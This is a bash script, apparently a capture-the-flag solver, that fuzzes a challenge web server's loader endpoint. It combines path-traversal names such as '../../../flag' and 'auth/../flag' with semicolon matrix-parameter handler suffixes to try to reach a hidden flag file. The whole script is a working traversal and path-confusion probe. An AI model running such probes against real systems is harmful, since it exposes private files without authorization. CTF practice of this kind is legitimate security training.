#!/usr/bin/env bash
set -euo pipefail

base="${1:-http://chal3.teagod.tech:34148}"
out_dir="$(cd "$(dirname "$0")" && pwd)/direct_loader_names"
mkdir -p "$out_dir"

names=(
  "auth"
  "flag"
  "flag.txt"
  "/flag"
  "../flag"
  "../../flag"
  "../../../flag"
  "auth/../flag"
  "manual.css"
  "manual"
  "static"
  "component"
  "admin"
  "login"
  "vault"
  "debug"
)

orders=(
  "name=N;handler=component"
  "handler=component;name=N"
  "handler=static;name=N"
  "name=N;handler=static"
)

{
  printf 'base=%s\n' "$base"
  i=0
  for name in "${names[@]}"; do
    enc="$(python3 -c 'import sys, urllib.parse; print(urllib.parse.quote(sys.argv[1], safe=""))' "$name")"
    for order in "${orders[@]}"; do
      suffix="${order/N/$enc}"
      for prefix in "/assets/manual.css" "/assets/manual.css/.." "/"; do
        i=$((i + 1))
        path="${prefix};${suffix}"
        body="$out_dir/$(printf '%03d' "$i").body"
        headers="$out_dir/$(printf '%03d' "$i").headers"
        : > "$body"; : > "$headers"
        code="$(curl -sS -m 10 -D "$headers" -o "$body" -w '%{http_code}' "$base$path" || true)"
        bytes="$(wc -c < "$body" | tr -d ' ')"
        ctype="$(awk 'BEGIN{IGNORECASE=1}/^Content-Type:/{print $0}' "$headers" | tr -d '\r' | tail -1)"
        printf '%-80s code=%s bytes=%s %s' "$path" "$code" "$bytes" "$ctype"
        if [[ "$bytes" -gt 0 && "$bytes" -le 200 ]]; then
          printf ' body='
          LC_ALL=C tr '\n' ' ' < "$body" | head -c 160
        else
          printf ' head='
          xxd -p -l 16 "$body"
        fi
        printf '\n'
      done
    done
  done
} | tee "$out_dir/summary.txt"
